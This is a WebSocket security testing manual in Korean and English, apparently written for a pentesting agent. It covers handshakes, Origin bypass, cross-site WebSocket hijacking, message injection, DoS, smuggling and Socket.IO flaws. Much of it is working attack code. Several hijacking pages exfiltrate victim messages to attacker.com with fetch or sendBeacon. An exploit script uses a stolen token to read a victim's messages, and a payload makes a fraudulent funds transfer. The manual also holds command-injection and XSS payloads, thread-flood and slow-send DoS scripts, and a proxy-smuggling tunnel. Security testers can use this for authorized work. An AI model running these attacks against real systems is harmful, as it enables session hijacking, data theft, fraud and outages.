> 구조: 상반부의 기존 내용은 주 라인(핸드셰이크 / Origin / CSWSH / 인젝션); 하반부는 보충 심화(스머글링, Socket.IO). 짧은 표에서 지명하지 않으면 먼저 핸드셰이크+권한 초과 메시지.
>
> `src-value-hunting`과 충돌할 때는 rules를 기준으로 함. Origin 누락만 있고 타인 데이터를 읽거나 수정하지 못한 경우 → 기본적으로 작성하지 않음.

## 1. 기존 지식 베이스

# WebSocket 보안 테스트 매뉴얼

## 1. WebSocket 기초

### 1.1 WebSocket 핸드셰이크

```http
GET /chat HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://target.com

HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

### 1.2 WebSocket 식별

```bash
# JS 파일에서 찾기
grep -r "new WebSocket" *.js
grep -r "ws://" *.js
grep -r "wss://" *.js

# 네트워크 요청에서 찾기 (js-reverse MCP 사용)
list_network_requests()
# Upgrade: websocket 요청 찾기
```

---

## 2. Origin 검증 우회

### 2.1 원리

```
WebSocket 연결은 Origin 헤더를 검증하여 교차 사이트 공격을 방지해야 합니다

정상: Origin: https://target.com → 허용
공격: Origin: https://attacker.com → 거부되어야 함

서버가 검증하지 않거나 엄격하게 검증하지 않으면 → 크로스 사이트 WebSocket 하이재킹
```

### 2.2 테스트 방법

```python
import websocket

def test_origin_bypass(ws_url):
    """Origin 검증 테스트"""
    
    origins_to_test = [
        "https://attacker.com",
        "https://target.com.attacker.com",
        "https://attacker.com.target.com",
        "null",
        "",
        "https://target.com:@attacker.com",
    ]
    
    for origin in origins_to_test:
        try:
            ws = websocket.create_connection(
                ws_url,
                header=[f"Origin: {origin}"]
            )
            
            print(f"[+] Origin 우회 성공: {origin}")
            
            # 메시지 수신 시도
            result = ws.recv()
            print(f"    수신됨: {result[:100]}")
            
            ws.close()
            
        except Exception as e:
            print(f"[-] Origin 거부됨: {origin}")
            print(f"    오류: {str(e)[:50]}")
```

### 2.3 Bash 테스트

```bash
# websocat 테스트
websocat -H "Origin: https://attacker.com" wss://target.com/chat

# wscat 테스트
wscat -c wss://target.com/chat --origin https://attacker.com
```

---

## 3. 인증 테스트

### 3.1 인증 방식

```
1. URL 파라미터: wss://target.com/chat?token=xxx
2. Cookie: 핸드셰이크 시 자동 전송
3. 사용자 지정 헤더: Sec-WebSocket-Protocol: token.xxx
4. 첫 번째 메시지: {"type": "auth", "token": "xxx"}
```

### 3.2 인증 누락 테스트

```python
def test_ws_auth(ws_url):
    """WebSocket 인증 테스트"""
    
    # 인증 정보 없이 연결
    try:
        ws = websocket.create_connection(ws_url)
        
        print("[!] 인증 없이 연결 가능")
        
        # 메시지 전송 시도
        ws.send('{"type": "message", "content": "test"}')
        
        # 응답 수신
        result = ws.recv()
        print(f"응답: {result}")
        
        ws.close()
        
    except Exception as e:
        print(f"연결 실패: {e}")
```

### 3.3 Token 재전송 테스트

```python
def test_token_replay(ws_url, old_token):
    """Token 재전송 가능 여부 테스트"""
    
    # 만료/폐기된 token 사용
    ws_url_with_token = f"{ws_url}?token={old_token}"
    
    try:
        ws = websocket.create_connection(ws_url_with_token)
        print("[!] Token 재전송 가능")
        ws.close()
    except:
        print("[-] Token 재전송 불가")
```

---

## 4. 메시지 주입

### 4.1 JSON 주입

```python
def test_message_injection(ws_url, token):
    """테스트 메시지 주입"""
    
    ws = websocket.create_connection(f"{ws_url}?token={token}")
    
    # 정상 메시지
    normal_msg = '{"type": "message", "content": "Hello"}'
    ws.send(normal_msg)
    
    # 주입 테스트
    injection_payloads = [
        # XSS
        '{"type": "message", "content": "<script>alert(1)</script>"}',
        
        # SQL 인젝션
        '{"type": "search", "query": "test\' OR \'1\'=\'1"}',
        
        # 명령어 인젝션
        '{"type": "ping", "host": "127.0.0.1; whoami"}',
        
        # 타입 혼동
        '{"type": "message", "userId": {"$ne": null}}',
        
        # 권한 초과
        '{"type": "message", "targetUserId": "VICTIM_ID"}',
    ]
    
    for payload in injection_payloads:
        ws.send(payload)
        try:
            response = ws.recv()
            print(f"Payload: {payload[:50]}")
            print(f"Response: {response[:100]}")
        except:
            pass
    
    ws.close()
```

### 4.2 바이너리 메시지 주입

```python
def test_binary_injection(ws_url):
    """테스트 바이너리 메시지"""
    
    ws = websocket.create_connection(ws_url)
    
    # 바이너리 데이터 전송
    binary_payloads = [
        b"\x00\x00\x00\x01",  # 비정상 데이터
        b"\xff" * 1000,       # 대량 데이터
        b"A" * 10000,         # 매우 긴 데이터
    ]
    
    for payload in binary_payloads:
        ws.send_binary(payload)
        try:
            response = ws.recv()
            print(f"Binary payload sent, response: {response[:50]}")
        except:
            pass
    
    ws.close()
```

---

## 5. 크로스 사이트 WebSocket 하이재킹(CSWSH)

### 5.1 원리

```
CSRF와 유사하지만 WebSocket을 대상으로 함

1. 피해자가 공격자 웹사이트를 방문
2. 공격자 웹사이트의 JS가 대상 WebSocket에 연결
3. 브라우저가 피해자의 Cookie를 자동으로 전송
4. 공격자가 WebSocket을 통해 작업을 수행하거나 데이터를 탈취
```

### 5.2 PoC 페이지

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSWSH PoC</title>
</head>
<body>
    <h1>교차 사이트 WebSocket 하이재킹 PoC</h1>
    <div id="output"></div>
    
    <script>
        // 대상 WebSocket에 연결
        const ws = new WebSocket('wss://target.com/chat');
        
        ws.onopen = function() {
            log('WebSocket 연결 성공');
            
            // 메시지 전송
            ws.send(JSON.stringify({
                type: 'getMessages',
                limit: 100
            }));
        };
        
        ws.onmessage = function(event) {
            log('메시지 수신: ' + event.data);
            
            // 데이터를 공격자 서버로 전송
            fetch('https://attacker.com/steal', {
                method: 'POST',
                body: event.data
            });
        };
        
        ws.onerror = function(error) {
            log('오류: ' + error);
        };
        
        function log(msg) {
            document.getElementById('output').innerHTML += msg + '<br>';
        }
    </script>
</body>
</html>
```

### 5.3 방어 검사

```python
def test_cswsh_protection(ws_url):
    """CSWSH 보호 탐지"""
    
    # 1. Origin 검증 여부 확인
    # 2. CSRF Token 사용 여부 확인
    # 3. Sec-WebSocket-Key 검증 여부 확인
    
    # 악성 Origin에서 연결
    try:
        ws = websocket.create_connection(
            ws_url,
            header=["Origin: https://attacker.com"]
        )
        print("[!] CSWSH 보호 없음(Origin 미검증)")
        ws.close()
    except:
        print("[+] CSWSH 보호 있음(Origin 검증)")
```

---

## 6. 정보 유출

### 6.1 민감 데이터 유출

```python
def monitor_ws_messages(ws_url, token):
    """WebSocket 메시지를 모니터링하여 민감 정보 탐색"""
    
    ws = websocket.create_connection(f"{ws_url}?token={token}")
    
    sensitive_patterns = [
        r'\b\d{15,19}\b',  # 신용카드 번호
        r'\b\d{3}-\d{2}-\d{4}\b',  # SSN
        r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',  # Email
        r'\b\d{11}\b',  # 휴대폰 번호
        r'password',
        r'token',
        r'secret',
    ]
    
    import re
    
    for _ in range(100):
        try:
            msg = ws.recv()
            
            for pattern in sensitive_patterns:
                if re.search(pattern, msg, re.IGNORECASE):
                    print(f"[!] 민감한 정보 발견: {pattern}")
                    print(f"    메시지: {msg[:200]}")
        except:
            break
    
    ws.close()
```

### 6.2 js-reverse MCP를 사용한 분석

```python
# js-reverse MCP의 get_websocket_messages 사용
# 모든 WebSocket 메시지 가져오기

# 1. 대상 페이지 열기
# 2. WebSocket 연결 트리거
# 3. get_websocket_messages() 호출
# 4. 메시지 내용 분석
```

---

## 7. DoS 공격

### 7.1 대량 연결

```python
import threading

def dos_connections(ws_url, count=1000):
    """DoS: 대량 연결"""
    
    def connect():
        try:
            ws = websocket.create_connection(ws_url)
            # 연결 유지
            while True:
                ws.recv()
        except:
            pass
    
    threads = []
    for _ in range(count):
        t = threading.Thread(target=connect)
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
```

### 7.2 대용량 메시지 공격

```python
def dos_large_message(ws_url):
    """DoS: 매우 큰 메시지 전송"""
    
    ws = websocket.create_connection(ws_url)
    
    # 10MB 메시지 전송
    large_msg = "A" * (10 * 1024 * 1024)
    ws.send(large_msg)
    
    ws.close()
```

### 7.3 저속 공격

```python
def dos_slow_send(ws_url):
    """DoS: 느린 전송"""
    
    import socket
    import ssl
    import time
    
    # TCP 연결 설정
    sock = socket.create_connection(('target.com', 443))
    sock = ssl.wrap_socket(sock)
    
    # WebSocket 핸드셰이크 전송(저속)
    handshake = (
        "GET /chat HTTP/1.1\r\n"
        "Host: target.com\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "\r\n"
    )
    
    # 초당 1바이트 전송
    for byte in handshake.encode():
        sock.send(bytes([byte]))
        time.sleep(1)
    
    sock.close()
```

---

## 8. 테스트 도구

### 8.1 websocat

```bash
# 설치
# Linux: wget https://github.com/vi/websocat/releases/download/v1.11.0/websocat_linux64
# macOS: brew install websocat

# WebSocket 연결
websocat wss://target.com/chat

# 사용자 정의 헤더 포함
websocat -H "Origin: https://attacker.com" wss://target.com/chat

# 파일 내용 전송
cat payload.json | websocat wss://target.com/chat

# 수신한 메시지 저장
websocat wss://target.com/chat > messages.txt
```

### 8.2 wscat

```bash
# 설치
npm install -g wscat

# 연결
wscat -c wss://target.com/chat

# Origin 포함
wscat -c wss://target.com/chat --origin https://attacker.com

# 사용자 정의 헤더 포함
wscat -c wss://target.com/chat -H "Authorization: Bearer TOKEN"
```

### 8.3 Python websockets 라이브러리

```python
import asyncio
import websockets

async def test_websocket():
    uri = "wss://target.com/chat"
    
    async with websockets.connect(uri) as websocket:
        # 메시지 전송
        await websocket.send('{"type": "message", "content": "test"}')
        
        # 메시지 수신
        response = await websocket.recv()
        print(f"수신: {response}")

asyncio.run(test_websocket())
```

---

## 9. 실전 테스트 절차

### 9.1 정보 수집

```
1. WebSocket 엔드포인트 찾기 (JS 파일 또는 네트워크 요청에서)
2. 핸드셰이크 과정 분석 (인증 방식, Origin 검사)
3. 메시지 형식 분석 (JSON/바이너리/텍스트)
4. 메시지 유형 식별 (auth/message/command/subscribe)
```

### 9.2 보안 테스트

```
1. Origin 검증 테스트
2. 인증 테스트 (인증 없음/약한 인증/Token 재전송)
3. 메시지 주입 테스트 (XSS/SQL/명령 주입)
4. 권한 우회 테스트(다른 사람 메시지/방 접근)
5. CSWSH 테스트
6. 정보 유출 테스트
7. DoS 테스트(주의)
```

### 9.3 PoC 작성

```python
# 전체 PoC 예제
import websocket
import json

def exploit_websocket():
    """WebSocket 취약점 익스플로잇 PoC"""
    
    # 1. 연결(Origin 검사 우회)
    ws = websocket.create_connection(
        "wss://target.com/chat",
        header=["Origin: https://attacker.com"]
    )
    
    print("[+] WebSocket 연결 성공(Origin 검증 우회)")
    
    # 2. 인증(필요한 경우)
    auth_msg = json.dumps({
        "type": "auth",
        "token": "STOLEN_TOKEN"
    })
    ws.send(auth_msg)
    
    # 3. 타인 메시지 무단 접근
    get_messages = json.dumps({
        "type": "getMessages",
        "userId": "VICTIM_ID"
    })
    ws.send(get_messages)
    
    # 4. 응답 수신
    response = ws.recv()
    print(f"[+] 피해자 메시지 획득: {response}")
    
    # 5. 연결 종료
    ws.close()

exploit_websocket()
```

---

## 10. 방어 탐지

```python
# 보안 보호 기능 감지

# 1. Origin 검증
# 특징: 화이트리스트 외 Origin 거부됨

# 2. 인증 요구 사항
# 특징: Token이 없으면 연결하거나 메시지를 수신할 수 없음

# 3. 속도 제한
# 특징: 짧은 시간에 많은 메시지가 제한됨

# 4. 메시지 검증
# 특징: 악성 메시지가 필터링되거나 거부됨

# 5. CSRF Token
# 특징: 핸드셰이크 시 CSRF Token이 필요함
```

---

## 12. 참고 리소스

```
# WebSocket 보안
https://portswigger.net/web-security/websockets

# CSWSH
https://christian-schneider.net/CrossSiteWebSocketHijacking.html

# WebSocket 도구
https://github.com/vi/websocat
https://github.com/websockets/wscat
```

---

## 2. 보충: websocket

### websocket

### WebSocket Security

## 0. QUICK START

During proxy or raw traffic review, watch for:

```http
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: optional-subprotocol
```

Server success response indicators:

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

**Routing note**: in Burp/browser DevTools, filter for `101` and `Upgrade: websocket`; for deeper API testing, align authn/authz models through `api-sec`.

---

## 1. PROTOCOL BASICS

### Client request (typical)

- **`Upgrade: websocket`** and **`Connection: Upgrade`** — required upgrade handshake.
- **`Sec-WebSocket-Key`** — base64 nonce; server hashes with magic GUID and responds with **`Sec-WebSocket-Accept`**.
- **`Sec-WebSocket-Version: 13`** — current standard version for browser interoperability.

### Server response

- **`HTTP/1.1 101 Switching Protocols`** — handshake complete; subsequent frames are WebSocket binary/text frames per RFC.

Minimal conceptual flow:

```text
Client: HTTP GET + Upgrade headers
Server: 101 + Sec-WebSocket-Accept
Channel: framed messages (text/binary), ping/pong, close
```

---

## 2. CROSS-SITE WEBSOCKET HIJACKING (CSWSH)

### Condition

- The server **does not validate `Origin`** (or equivalent binding) on the WebSocket handshake, **and**
- The victim has an **active session** (cookie-based or browser-stored creds) to the target site.

Then a malicious page loaded in the victim’s browser may open a WebSocket **as the victim**, similar in spirit to CSRF but for a **persistent bidirectional channel**.

### Proof-of-concept pattern (laboratory / authorized target only)

```javascript
const ws = new WebSocket('wss://vulnerable.example.com/messages');
ws.onopen = () => { ws.send('HELLO'); };
ws.onmessage = (event) => {
  fetch('https://attacker.example.net/?' + encodeURIComponent(event.data));
};
```

**Testing notes**: Confirm whether **`Origin`** is checked, whether **cookies** are sent (`SameSite` rules), and whether **subprotocol** or **custom headers** are required—missing checks increase CSWSH risk.

---

## 3. TESTING WITH TOOLS

### wsrepl

```bash
pip install wsrepl
wsrepl -u wss://target.example.com/ws -P auth_plugin.py
```

Use a **plugin** to reproduce browser cookies, headers, or token refresh during the WebSocket lifecycle.

### ws-harness (bridge to HTTP for other tools)

```bash
python ws-harness.py -u "ws://127.0.0.1:8765/path" -m ./message.txt
```

Example downstream use with SQL injection tooling over the bridged HTTP surface (adjust URL to local listener):

```bash
sqlmap -u "http://127.0.0.1:8000/?fuzz=test" --batch
```

### Burp Suite ecosystem

- **SocketSleuth** — inspect and manipulate WebSocket traffic inside Burp.
- **WebSocket Turbo Intruder** — high-rate or scripted message fuzzing.

---

## 4. COMMON VULNERABILITIES

| Issue | Why it matters |
|-------|----------------|
| Missing **`Origin`** validation | Enables **CSWSH** from attacker-controlled pages |
| **Auth token in URL** (`wss://host/ws?token=...`) | Logs, proxies, Referer leakage, browser history |
| **No rate limiting** on messages | Abuse, brute force, DoS |
| **`ws://` instead of `wss://`** | Cleartext on the wire (MITM) |
| **Injection in message bodies** | SQLi, command injection, or XSS if content is stored/reflected elsewhere |

Example sensitive URL anti-pattern:

```text
wss://api.example.com/stream?access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

Prefer **Sec-WebSocket-Protocol**, **first-message auth**, or **cookie + CSRF token** patterns aligned with product constraints.

---

## 5. DECISION TREE

1. **Identify endpoint** — From JS bundles, Swagger, or `101` responses; note `wss` vs `ws`.
2. **Handshake review** — Are **`Origin`**, **Host**, and **Cookie** policies correct? Any token in query string?
3. **Session binding** — Reconnect with **another user’s** cookie jar in Burp; compare subscription topics and data leakage.
4. **CSWSH** — Load a **local HTML** page that connects to the target with victim session active; verify server rejects wrong **Origin** or uses non-cookie secret.
5. **Message semantics** — Fuzz JSON/text payloads for injection; mirror same logic as HTTP API testing.
6. **Transport** — Flag **`ws://`** in production; verify TLS and HSTS alignment.

---


## 7. CSWSH — STEP-BY-STEP EXPLOITATION

### Step 1: Confirm no Origin check on WS handshake

```text
### In Burp: intercept the WebSocket upgrade request
### Change Origin header to: https://attacker.com
### If 101 Switching Protocols returned → no Origin validation
### If 403/rejected → Origin is checked (test subdomain variants)
```

### Step 2: Craft attacker page

```html
<html>
<body>
<script>
const ws = new WebSocket('wss://target.com/ws');

ws.onopen = function() {
    // Connection established as victim (cookies sent automatically)
    console.log('Connected as victim');
    // Send commands as victim
    ws.send(JSON.stringify({action: 'get_profile'}));
    ws.send(JSON.stringify({action: 'list_messages'}));
};

ws.onmessage = function(event) {
    // Exfiltrate all received messages
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: event.data
    });
};

ws.onerror = function(err) {
    fetch('https://attacker.com/error?e=' + encodeURIComponent(err));
};
</script>
</body>
</html>
```

### Step 3: Cookies and session hijacking

```text
Browser behavior for WebSocket:
- Cookies for the target domain ARE sent automatically in the upgrade request
- SameSite=None cookies always sent
- SameSite=Lax cookies: NOT sent (WebSocket is not top-level navigation)
- SameSite=Strict cookies: NOT sent

Key question: is the session cookie SameSite=None or legacy (no SameSite attribute)?
→ Legacy cookies default to Lax in modern Chrome but None in older browsers
```

### Step 4: Read/write messages as victim

```javascript
// Attacker can both READ and WRITE on the WebSocket
// Read: financial data, private messages, admin commands
// Write: transfer funds, change settings, send messages as victim

ws.onopen = () => {
    // Write: perform actions as victim
    ws.send(JSON.stringify({
        action: 'transfer',
        to: 'attacker_account',
        amount: 10000
    }));
};

ws.onmessage = (e) => {
    const data = JSON.parse(e.data);
    if (data.type === 'balance') {
        // Read: exfiltrate sensitive data
        navigator.sendBeacon('https://attacker.com/data',
            JSON.stringify(data));
    }
};
```

---

## 8. WEBSOCKET SMUGGLING

### Concept

Use the WebSocket upgrade to bypass reverse proxy restrictions, then tunnel arbitrary HTTP traffic through the WebSocket connection.

### Upgrade-based proxy bypass

```text
1. Reverse proxy restricts access to /admin (returns 403)
2. Client sends legitimate WebSocket upgrade to /ws
3. Proxy allows the upgrade (101 response)
4. After upgrade, proxy stops inspecting the connection (raw TCP passthrough)
5. Client sends raw HTTP request through the "WebSocket" connection:
   GET /admin HTTP/1.1
   Host: backend-server
6. Backend processes the HTTP request → 200 OK with admin content
```

### H2-over-WebSocket smuggling

```text
1. Connect to target via WebSocket
2. After upgrade, send HTTP/2 preface through the WebSocket tunnel
3. Backend HTTP/2 handler processes the smuggled requests
4. Bypass WAF/proxy rules that only inspect HTTP/1.1 traffic
```

### Implementation with Python

```python
import websocket
import ssl

ws = websocket.create_connection(
    'wss://target.com/ws',
    header=['Origin: https://target.com'],
    sslopt={"cert_reqs": ssl.CERT_NONE}
)

### After upgrade, send raw HTTP through the tunnel
smuggled_request = (
    b"GET /admin/users HTTP/1.1\r\n"
    b"Host: internal-backend\r\n"
    b"Connection: close\r\n\r\n"
)
ws.send(smuggled_request, opcode=0x2)  # binary frame
response = ws.recv()
print(response)
```

### Proxy-specific behaviors

| Proxy | WebSocket Tunnel Behavior |
|-------|--------------------------|
| Nginx | Passes raw TCP after 101 — smuggling possible if backend doesn't validate WS frames |
| HAProxy | Depends on `option http-server-close` vs `tunnel` mode |
| AWS ALB | Terminates WebSocket — reframes traffic, harder to smuggle |
| Cloudflare | Inspects WebSocket frames — raw HTTP smuggling blocked |
| Varnish | Does not support WebSocket natively — upgrade may bypass cache entirely |

---

## 9. SOCKET.IO SPECIFIC VULNERABILITIES

### Namespace injection

Socket.IO supports namespaces (`/admin`, `/chat`). If authorization is only on the default namespace:

```javascript
// Client connects to privileged namespace without auth check
const adminSocket = io('https://target.com/admin');
adminSocket.on('connect', () => {
    adminSocket.emit('list_users');
});

// Server may not verify that the client is authorized for /admin namespace
```

### Event name injection

If event names are derived from user input:

```javascript
// Server-side vulnerable pattern:
socket.on(userInput, handler);

// Attacker sends event name that matches internal event:
socket.emit('__disconnect');     // force disconnect other clients
socket.emit('connection');        // re-trigger connection handler
socket.emit('error');             // trigger error handler
```

### Acknowledgement callback abuse

Socket.IO acknowledgements can return data. If the server sends sensitive data in ack callbacks:

```javascript
socket.emit('get_data', {id: 'admin'}, (response) => {
    // response may contain data the client shouldn't have access to
    fetch('https://attacker.com/exfil', {
        method: 'POST',
        body: JSON.stringify(response)
    });
});
```

### Polling fallback CSRF

Socket.IO falls back to HTTP long-polling when WebSocket is unavailable. The polling transport uses regular HTTP requests with cookies → susceptible to CSRF if no additional token verification:

```text
POST /socket.io/?EIO=4&transport=polling&sid=SESSION_ID
Content-Type: application/octet-stream

4{"type":2,"data":["transfer",{"to":"attacker","amount":1000}]}
```

---

## 10. WEBSOCKET MESSAGE INJECTION

### In intercepted connections (MITM on `ws://`)

If the application uses `ws://` (unencrypted), an attacker on the same network can inject messages:

```text
1. ARP spoofing or network position to intercept traffic
2. Identify WebSocket frames in TCP stream
3. Inject crafted frames between legitimate messages
4. Both client→server and server→client injection possible
```

### Application-level injection

When WebSocket messages are concatenated or interpolated without sanitization:

```javascript
// Vulnerable server-side handler:
socket.on('chat', (msg) => {
    // If msg contains JSON metacharacters:
    broadcast(`{"user":"${username}","msg":"${msg}"}`);
    // Injection: msg = '","admin":true,"msg":"hacked'
    // Result: {"user":"attacker","msg":"","admin":true,"msg":"hacked"}
});
```

### Stored XSS via WebSocket

```text
1. Send WebSocket message: <img src=x onerror=alert(document.cookie)>
2. Server stores message and broadcasts to all connected clients
3. If client renders message as HTML → stored XSS
4. All connected users affected simultaneously
```

---

## 11. BINARY WEBSOCKET MESSAGE MANIPULATION

### Protobuf deserialization

Applications using Protocol Buffers over WebSocket may be vulnerable to:

```text
1. Capture binary WebSocket frame
2. Decode protobuf structure (use protoc --decode_raw or protobuf-inspector)
3. Modify field values (e.g., change user_id, amount, role)
4. Re-encode and send modified frame
5. Server deserializes without re-validating field constraints
```

```bash
### Decode captured binary frame
echo "CAPTURED_HEX" | xxd -r -p | protoc --decode_raw

### Output: field structure with types and values
### Modify, re-encode, send back through WebSocket
```

### MessagePack deserialization

```python
import msgpack
import websocket

ws = websocket.create_connection('wss://target.com/ws')

### Decode received binary message
raw = ws.recv()
data = msgpack.unpackb(raw, raw=False)
### data = {'action': 'get_balance', 'user_id': 123}

### Modify and re-send
data['user_id'] = 1  # IDOR: access admin's balance
ws.send(msgpack.packb(data), opcode=0x2)
```

### Type confusion attacks

Binary serialization formats may allow type confusion:

```text
### Original: user_id as integer (field type 0)
### Modified: user_id as string "1 OR 1=1" (field type 2)
### If server doesn't validate types after deserialization → SQL injection

### Original: is_admin as boolean false (0x00)
### Modified: is_admin as boolean true (0x01)
### Direct privilege escalation if server trusts deserialized values
```

### Tools for binary WebSocket analysis

| Tool | Purpose |
|------|---------|
| Burp Suite + SocketSleuth | Intercept and modify binary frames |
| `protobuf-inspector` | Decode unknown protobuf structures |
| `msgpack-tools` | Encode/decode MessagePack CLI |
| `wsdump` (websocket-client) | Raw frame capture and replay |
| Wireshark | Dissect WebSocket frames at protocol level |
